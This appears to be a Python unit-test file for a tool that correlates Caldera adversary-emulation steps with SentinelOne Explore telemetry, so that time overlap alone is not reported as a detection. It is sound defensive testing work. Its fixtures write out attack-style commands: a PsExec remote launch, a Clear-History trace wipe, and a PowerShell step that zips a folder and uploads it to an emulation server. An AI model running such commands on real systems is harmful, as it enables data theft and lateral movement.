"""Checks that time overlap alone cannot become an S1 detection claim."""

import json
import tempfile
import unittest
from pathlib import Path

from correlate_s1 import command_correspondence, correlate, words, write_results


class CorrelationTests(unittest.TestCase):
    def setUp(self):
        self.report = {
            "host_group": [{"paw": "agent-a", "host": "SCRANTON"}],
            "steps": {"agent-a": {"steps": [
                {"link_id": "one", "ability_id": "ability-psexec", "name": "Remote launch",
                 "command": "& 'C:\\Tools\\PsExec64.exe' -p example-secret \\\\NASHUA -c python.exe",
                 "pid": 9220, "delegated": "2026-12-12T18:47:00Z", "run": "2026-12-12T18:48:00Z"},
                {"link_id": "two", "ability_id": "ability-clear", "name": "Clear history",
                 "command": "Clear-History", "pid": 1234,
                 "delegated": "2026-12-12T18:47:00Z", "run": "2026-12-12T18:48:00Z"},
            ]}},
        }
        self.explore = {
            "windows_host": "SCRANTON", "collection_status": "success", "window_finalized": True,
            "window_start": "2026-12-12T18:46:30Z", "window_end": "2026-12-12T18:49:30Z",
            "events": [], "event_count": 0,
        }

    def test_indicator_follows_matched_process_without_leaking_password(self):
        self.explore["events"] = [
            {"threat_id": "threat-a", "matched_time_utc": "2026-12-12T18:47:30Z",
             "event": {"id": "process", "processName": "PsExec64.exe", "pid": 9220,
                       "eventType": "Process Creation", "processUniqueKey": "proc-a",
                       "processCmd": "-p example-secret \\\\NASHUA"}},
            {"threat_id": "threat-a", "matched_time_utc": "2026-12-12T18:47:31Z",
             "event": {"id": "indicator", "processUniqueKey": "proc-a",
                       "eventType": "Behavioral Indicators",
                       "indicatorName": "Remote Execution"}},
        ]
        self.explore["event_count"] = 2
        result = correlate(self.report, [], self.explore)
        first, second = result["results"]
        self.assertEqual(first["s1_assessment"], "s1_specific_indicator_observed")
        self.assertEqual(first["matched_indicators"], ["Remote Execution"])
        self.assertEqual(second["s1_assessment"], "no_matched_explore_evidence")
        self.assertNotIn("example-secret", str(result))

    def test_matching_command_is_process_evidence_without_indicator(self):
        self.report["steps"]["agent-a"]["steps"][0].update({
            "command": "Compress-Archive -Path C:\\Users\\Public\\Supplies -DestinationPath C:\\Users\\Public\\supplies.zip -Force; Import-Module .\\upload.ps1; Upload-File -Uri http://10.77.29.10:8888/file/upload",
            "pid": 10872,
        })
        self.explore["events"] = [{
            "threat_id": "threat-a", "matched_time_utc": "2026-12-12T18:47:30Z",
            "event": {"id": "process-upload", "eventType": "Process Creation",
                      "processName": "powershell.exe", "pid": 10872,
                      "processUniqueKey": "process-upload",
                      "processCmd": "-ExecutionPolicy Bypass -C \"Compress-Archive -Path C:\\Users\\Public\\Supplies -DestinationPath C:\\Users\\Public\\supplies.zip -Force; Import-Module .\\upload.ps1; Upload-File -Uri http://10.77.29.10:8888/file/upload\""},
        }]
        self.explore["event_count"] = 1
        first, second = correlate(self.report, [], self.explore)["results"]
        self.assertEqual(first["s1_assessment"], "s1_process_observed")
        self.assertEqual(first["command_evidence_status"], "matched")
        self.assertEqual(first["matched_command_process_event_ids"], ["process-upload"])
        self.assertTrue(first["matched_events"][0]["caldera_command_comparison"]["pid_matches"])
        self.assertEqual(second["command_evidence_status"], "no_match_in_explore")

    def test_truncated_command_matches_on_pid_and_distinctive_terms(self):
        command = "Compress-Archive -Path C:\\Users\\Public\\Supplies -DestinationPath C:\\Users\\Public\\supplies.zip -Force; Import-Module upload.ps1; Upload-File -Uri http://10.77.29.10:8888/file/upload; " + "Write-Output extra_data; " * 80
        step = {"pid": "10872", "_command": command, "_words": words(command)}
        event = {"eventType": "Process Creation", "pid": 10872,
                 "processCmd": "Compress-Archive -Path C:\\Users\\Public\\Supplies -DestinationPath C:\\Users\\Public\\supplies.zip -Force; Import-Module upload.ps1; Upload-File -Uri http://10.77.29.10:8888/file/upload"}
        comparison = command_correspondence(step, event, "pid")
        self.assertTrue(comparison["matched"])
        self.assertLess(comparison["similarity"], 0.75)

    def test_time_only_indicator_is_ambiguous(self):
        self.explore["events"] = [
            {"matched_time_utc": "2026-12-12T18:47:30Z",
             "event": {"eventType": "Indicator", "indicatorDescription": "Suspicious"}}
        ]
        self.explore["event_count"] = 1
        result = correlate(self.report, [], self.explore)
        self.assertTrue(all(row["s1_assessment"] == "ambiguous" for row in result["results"]))

    def test_generic_memory_indicator_is_not_a_detection(self):
        self.explore["events"] = [
            {"threat_id": "threat-a", "matched_time_utc": "2026-12-12T18:47:30Z",
             "event": {"eventType": "Behavioral Indicators", "indicatorName": "Remote Memory Allocation",
                       "processName": "PsExec64.exe", "pid": 9220, "processUniqueKey": "proc-a"}}
        ]
        self.explore["event_count"] = 1
        result = correlate(self.report, [], self.explore)
        self.assertEqual(result["results"][0]["s1_assessment"], "s1_generic_indicator_only")

    def test_specific_indicator_links_via_responsible_parent_process(self):
        self.explore["events"] = [
            {"threat_id": "threat-a", "matched_time_utc": "2026-12-12T18:47:30Z",
             "event": {"eventType": "Process Creation", "processName": "PsExec64.exe",
                       "pid": 9220, "processUniqueKey": "proc-a"}},
            {"threat_id": "threat-a", "matched_time_utc": "2026-12-12T18:47:31Z",
             "event": {"eventType": "Behavioral Indicators", "indicatorName": "Service Create",
                       "indicatorDescription": "lab-service", "processUniqueKey": "target-a",
                       "parentProcessUniqueKey": "proc-a", "pid": 0}},
        ]
        self.explore["event_count"] = 2
        result = correlate(self.report, [], self.explore)
        self.assertEqual(result["results"][0]["s1_assessment"], "s1_specific_indicator_observed")
        self.assertEqual(result["results"][0]["matched_specific_indicators"], ["Service Create"])

    def test_empty_or_partial_explore_is_not_assessable(self):
        result = correlate(self.report, [], self.explore)
        self.assertTrue(all(row["s1_assessment"] == "not_assessable" for row in result["results"]))
        self.assertTrue(all(row["command_evidence_status"] == "not_assessable" for row in result["results"]))
        self.explore["collection_status"] = "partial"
        result = correlate(self.report, [], self.explore)
        self.assertTrue(all(row["s1_assessment"] == "not_assessable" for row in result["results"]))

    def test_indicator_follows_grandchild_process(self):
        self.explore["events"] = [
            {"threat_id": "threat-a", "matched_time_utc": "2026-12-12T18:47:10Z",
             "event": {"id": "root", "eventType": "Process Creation", "processName": "PsExec64.exe",
                       "pid": 9220, "processUniqueKey": "root"}},
            {"threat_id": "threat-a", "matched_time_utc": "2026-12-12T18:47:11Z",
             "event": {"id": "child", "eventType": "Process Creation", "processName": "cmd.exe",
                       "processUniqueKey": "child", "parentProcessUniqueKey": "root"}},
            {"threat_id": "threat-a", "matched_time_utc": "2026-12-12T18:47:12Z",
             "event": {"id": "grandchild", "eventType": "Process Creation", "processName": "sc.exe",
                       "processUniqueKey": "grandchild", "parentProcessUniqueKey": "child"}},
            {"threat_id": "threat-a", "matched_time_utc": "2026-12-12T18:47:13Z",
             "event": {"id": "indicator", "eventType": "Behavioral Indicators",
                       "indicatorName": "Service Create", "processUniqueKey": "grandchild"}},
        ]
        rows = correlate(self.report, [], self.explore)["results"]
        self.assertEqual(rows[0]["matched_specific_indicators"], ["Service Create"])
        self.assertIn("descendant_process", {e["match_basis"] for e in rows[0]["matched_events"]})
        self.assertEqual(rows[1]["s1_assessment"], "no_matched_explore_evidence")

    def test_matched_file_event_does_not_claim_agent_process_tree(self):
        self.explore["events"] = [
            {"threat_id": "threat-a", "matched_time_utc": "2026-12-12T18:47:10Z",
             "event": {"id": "file", "eventType": "File Creation",
                       "fileFullName": "C:\\Tools\\PsExec64.exe", "processUniqueKey": "sandcat"}},
            {"threat_id": "threat-a", "matched_time_utc": "2026-12-12T18:47:11Z",
             "event": {"id": "indicator", "eventType": "Behavioral Indicators",
                       "indicatorName": "Unrelated Agent Behavior", "processUniqueKey": "sandcat"}},
        ]
        first = correlate(self.report, [], self.explore)["results"][0]
        self.assertEqual(first["s1_assessment"], "s1_process_observed")
        self.assertEqual(first["matched_specific_indicators"], [])

    def test_another_ability_root_blocks_descendant_claim(self):
        self.explore["events"] = [
            {"threat_id": "threat-a", "matched_time_utc": "2026-12-12T18:47:10Z",
             "event": {"id": "root-a", "eventType": "Process Creation", "processName": "PsExec64.exe",
                       "pid": 9220, "processUniqueKey": "root-a"}},
            {"threat_id": "threat-a", "matched_time_utc": "2026-12-12T18:47:11Z",
             "event": {"id": "root-b", "eventType": "Process Creation", "processName": "powershell.exe",
                       "pid": 1234, "processUniqueKey": "root-b", "parentProcessUniqueKey": "root-a"}},
            {"threat_id": "threat-a", "matched_time_utc": "2026-12-12T18:47:12Z",
             "event": {"id": "indicator", "eventType": "Behavioral Indicators",
                       "indicatorName": "History Cleared", "processUniqueKey": "root-b"}},
        ]
        first, second = correlate(self.report, [], self.explore)["results"]
        self.assertEqual(first["matched_specific_indicators"], [])
        self.assertEqual(second["matched_specific_indicators"], ["History Cleared"])

    def test_late_descendant_does_not_inherit_finished_ability(self):
        self.explore["events"] = [
            {"threat_id": "threat-a", "matched_time_utc": "2026-12-12T18:47:55Z",
             "event": {"id": "root", "eventType": "Process Creation", "pid": 9220,
                       "processUniqueKey": "root"}},
            {"threat_id": "threat-a", "matched_time_utc": "2026-12-12T18:48:04Z",
             "event": {"id": "settling", "eventType": "File Creation",
                       "processUniqueKey": "root"}},
            {"threat_id": "threat-a", "matched_time_utc": "2026-12-12T18:48:46Z",
             "event": {"id": "later-process", "eventType": "Process Creation",
                       "processUniqueKey": "later", "parentProcessUniqueKey": "root"}},
            {"threat_id": "threat-a", "matched_time_utc": "2026-12-12T18:48:47Z",
             "event": {"id": "later-indicator", "eventType": "Behavioral Indicators",
                       "indicatorName": "Service Create", "processUniqueKey": "later",
                       "parentProcessUniqueKey": "root"}},
        ]
        first = correlate(self.report, [], self.explore)["results"][0]
        ids = {event["event_id"] for event in first["matched_events"]}
        self.assertIn("root", ids)
        self.assertIn("settling", ids)
        self.assertNotIn("later-process", ids)
        self.assertNotIn("later-indicator", ids)
        self.assertEqual(first["matched_specific_indicators"], [])

    def test_routine_time_overlap_is_not_ambiguous(self):
        self.explore["events"] = [
            {"matched_time_utc": "2026-12-12T18:47:30Z",
             "event": {"eventType": "Network Action", "processName": "unrelated.exe"}}
        ]
        rows = correlate(self.report, [], self.explore)["results"]
        self.assertTrue(all(row["s1_assessment"] == "no_matched_explore_evidence" for row in rows))

    def test_rebuild_preserves_previous_files_and_writes_evidence_columns(self):
        with tempfile.TemporaryDirectory() as directory:
            run_dir = Path(directory)
            (run_dir / "caldera-report.json").write_text(json.dumps(self.report), encoding="utf-8")
            (run_dir / "s1-explore-events.json").write_text(json.dumps(self.explore), encoding="utf-8")
            (run_dir / "s1-ability-correlation.json").write_text("previous JSON", encoding="utf-8")
            (run_dir / "s1-ability-correlation.csv").write_text("previous CSV", encoding="utf-8")
            write_results(run_dir)
            self.assertEqual((run_dir / "s1-ability-correlation.before-process-tree.json").read_text(),
                             "previous JSON")
            self.assertEqual((run_dir / "s1-ability-correlation.before-process-tree.csv").read_text(),
                             "previous CSV")
            self.assertIn("matched_descendant_event_count",
                          (run_dir / "s1-ability-correlation.csv").read_text(encoding="utf-8-sig"))

    def test_correlation_records_no_story_scope_and_current_agent_observation(self):
        with tempfile.TemporaryDirectory() as directory:
            run_dir = Path(directory)
            explore = dict(self.explore, threat_ids_scanned=[],
                           coverage_status="no_known_threat_stories")
            (run_dir / "caldera-report.json").write_text(json.dumps(self.report), encoding="utf-8")
            (run_dir / "s1-explore-events.json").write_text(json.dumps(explore), encoding="utf-8")
            (run_dir / "s1-agent-status.json").write_text(json.dumps({
                "observation": "found", "collected_at": "2026-12-12T19:30:00Z"}), encoding="utf-8")
            output = write_results(run_dir)
            self.assertEqual(output["s1_explore_coverage_status"], "no_known_threat_stories")
            self.assertEqual(output["s1_agent_observation_at_collection"], "found")
            self.assertTrue(all(row["s1_assessment"] == "not_assessable"
                                for row in output["results"]))
            self.assertIn("s1_explore_coverage_status",
                          (run_dir / "s1-ability-correlation.csv").read_text(encoding="utf-8-sig"))


if __name__ == "__main__":
    unittest.main()
